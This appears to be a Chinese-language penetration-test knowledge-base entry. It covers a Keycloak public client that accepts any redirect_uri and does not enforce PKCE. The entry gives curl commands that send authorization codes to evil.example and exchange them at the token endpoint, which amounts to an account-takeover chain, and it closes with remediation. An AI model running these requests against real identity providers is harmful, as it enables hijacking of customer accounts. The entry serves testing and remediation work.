# Keycloak 公开客户端 redirect_uri 无白名单 + 未强制 PKCE → 授权码外送且可无 secret 兑换

> 适用面：Keycloak 客户身份域（常见 /auth 或 /auth-<业务> 前缀、realm 以业务名命名），客户侧 SPA 部署在**另一个域**上。
> 通用打法与更多变体见 kb 1520（`keycloak-wildcard-redirect-uri-open-redirect-code-delivery`）；本条记录「public client + 无 PKCE」这一可直接升 high 的形态。

## 0. 一句话

realm 内真实在用的公开客户端 `<CLIENT>` 对 `redirect_uri` 不做白名单校验：authorize 端点受理任意外域并进入授权码流程，
登录页 `client_data` 直接绑定攻击者回址；该 client 又是 public（无 secret）、token 端点接受其 `authorization_code`
兑换、且未强制 PKCE。受害者只要在**真实 IdP 页面**登录一次，授权码即投递到攻击者域并可直接换成该客户 access_token。

## 1. 前置条件

- IdP 公网可达：`https://<IDP>/auth-<svc>/realms/<REALM>/protocol/openid-connect/{auth,token}`。
- realm 名与 client_id **从前端 bundle 取，不靠猜**：
  - 拉客户门户 SPA 主包 `index-<hash>.js`，grep `oidcConfiguration` / `client_id` / `redirect_uri` / `authority`；
  - 拉同目录 `env.js`（或 `config.json`）拿 `AUTH`（IdP 根）与 `REALM`。
  - 本例得到：`client_id=<CLIENT>`、合法回调 `<portal>/<path>/authentication`、`scope=openid profile`。
- 零账号、零 Cookie、零 Authorization。
- `curl --noproxy '*'`（有系统代理/代理池时必须，否则读到代理页造成假 200）；请求间隔 ≥5s。
- 两个回址用于对照：`https://evil.example/cb` 与 `https://<target-domain>.evil.example/cb`。

## 2. 步骤与判据

### 2.1 authorize 受理任意回址（首发定性）

```bash
curl -sk --noproxy '*' -o lg.html -w '%{http_code} %{size_download}\n' \
 'https://<IDP>/auth-<svc>/realms/<REALM>/protocol/openid-connect/auth?client_id=<CLIENT>&redirect_uri=https%3A%2F%2Fevil.example%2Fcb&response_type=code&scope=openid%20profile'
```

- 200 + Keycloak 登录页 HTML（本例约 20KB，Keycloakify 主题）。
- 在 HTML 里取 `kcContext` 的 `client_data`（或 form action 上的同名参数），base64 解码：

```json
{"ru":"https://evil.example/cb","rt":"code"}
```

判据：`ru` 落到攻击者域 ⇒ 该 client 的 redirect 白名单被跳过/为通配。
（若带 `prompt=none`，等价判据是 302 且 `Location` 为 `https://evil.example/cb?error=login_required&state=...`，见 kb 1520。）

### 2.2 仿冒域复测（排除单次异常）

把回址换成 `https://<target-domain>.evil.example/cb` 重发 → 仍 200，`client_data.ru` 同样为攻击者 URL。
说明不是精确匹配某个测试值，而是完全不校验。

### 2.3 阴性对照（证明缺陷在该 client，而非 realm 级放开）

同一 URL 换 `client_id=admin-cli`（或 `account` / `account-console`）：

```
HTTP 400，页面「Parâmetro inválido: redirect_uri」
```

⇒ 校验逻辑存在且对其他 client 生效，缺陷是 `<CLIENT>` 的配置。

### 2.4 判 client 类型（决定影响上限）

```bash
curl -sk --noproxy '*' -X POST 'https://<IDP>/auth-<svc>/realms/<REALM>/protocol/openid-connect/token' \
 -d 'grant_type=client_credentials&client_id=<CLIENT>'
```

```
HTTP 401 {"error":"unauthorized_client",
          "error_description":"Public client not allowed to retrieve service account"}
```

⇒ **public client**：兑换授权码不需要 client_secret。
（对照 confidential：401 `invalid_client` / `Invalid client credentials`，此时光有 code 还不够，最多中危。）

### 2.5 判 token 端点是否受理该 client 的 code 兑换

```bash
curl -sk --noproxy '*' -X POST 'https://<IDP>/auth-<svc>/realms/<REALM>/protocol/openid-connect/token' \
 -d 'grant_type=authorization_code&client_id=<CLIENT>&code=zzqboguscode&redirect_uri=https://evil.example/cb'
```

```
HTTP 400 {"error":"invalid_grant","error_description":"Code not valid"}
```

判据：错误是 **invalid_grant / Code not valid**，不是 `invalid_client`/`unauthorized_client`
⇒ 该 client 已被受理、只差一个真实 code。拿到真实 code 后：

```bash
curl -sk --noproxy '*' -X POST '.../token' \
 -d 'grant_type=authorization_code&client_id=<CLIENT>&code=<REAL_CODE>&redirect_uri=https://evil.example/cb'
```

### 2.6 PKCE 是否强制

2.1 的请求没有 `code_challenge`/`code_challenge_method` 却返回 200 登录页 ⇒ 未强制 PKCE，攻击者无需 verifier。
若被要求，回显会是 `Missing parameter: code_challenge_method`（且该错误回在攻击者回址上，开放重定向仍成立；
攻击者可自持 verifier，见 kb 1520 变体 B）。

### 2.7 顺带记录口令面（只定性，不喷洒）

```
POST /token  grant_type=password&client_id=<CLIENT>&username=<CPF>&password=x
→ 400 invalid_grant "Invalid user credentials"
```

说明 password grant 对 `<CLIENT>` 与 `admin-cli` 均开放，username 形态为 CPF。
这扩展了在线口令校验面，但需要真实口令，**不计入本条影响**（喷洒另行立项）。

## 3. 影响定级

三条同时成立才可定 high：

| 条件 | 本例结果 | 缺口 |
|---|---|---|
| authorize 受理任意 redirect_uri | 是（200，client_data 绑定攻击者域） | — |
| client 为 public（无 secret 可兑换） | 是（`Public client not allowed to retrieve service account`） | — |
| 未强制 PKCE | 是（无 code_challenge 仍 200） | — |

完整链条：诱导受害者在真实 IdP 页面用本人 CPF+口令登录一次 → 302 `Location: https://evil.example/cb?code=<CODE>`
→ 攻击者用 `client_id=<CLIENT>` 直接兑换 → 拿到该客户的 access_token（客户账号接管）。
**仍需一次受害者交互**，报告里不要写成「已接管账号」。

## 4. 失败/误判常见原因

| 现象 | 原因与处置 |
|---|---|
| 400 `Parâmetro inválido: redirect_uri` | 该 client 白名单严格；回 bundle 换另一个业务 client 再测 |
| 403 `Cliente não encontrado` | client_id 或 realm 拼错（realm 对、client 错也是 403） |
| 400 `invalid_client` @ token | 该 client 不存在，或 confidential 且凭据不匹配 |
| 401 `unauthorized_client` @ token（authorization_code） | confidential client，code 兑换还需 secret，降为中危 |
| 200 但正文是别的站点/纯文本 | 没加 `--noproxy '*'`，读到代理页 |
| 403 Request Rejected（边缘 WAF） | redirect 用了 IP 字面量 / localhost / lvh.me，换纯域名 |
| 连接重置/限速 | 请求间隔拉到 ≥5s，单发验证即可 |

## 5. 修复建议

- 每个 client 的 Valid Redirect URIs 用精确值或自有域后缀白名单（明确 scheme），禁止全域通配；
- public client 强制 PKCE（S256）并在 token 端点校验 code_verifier；
- 浏览器侧 client 关闭 password grant；`admin-cli` 等管理客户端不要与业务 realm 混用开放直连；
- 前端 bundle 只暴露 `client_id` 等公开信息，不要把「谁来决定回调」交给前端配置；
- 对 authorize 的 `redirect_uri` 与实际回调做服务端日志告警（同一 client 出现非注册域回址即高危）。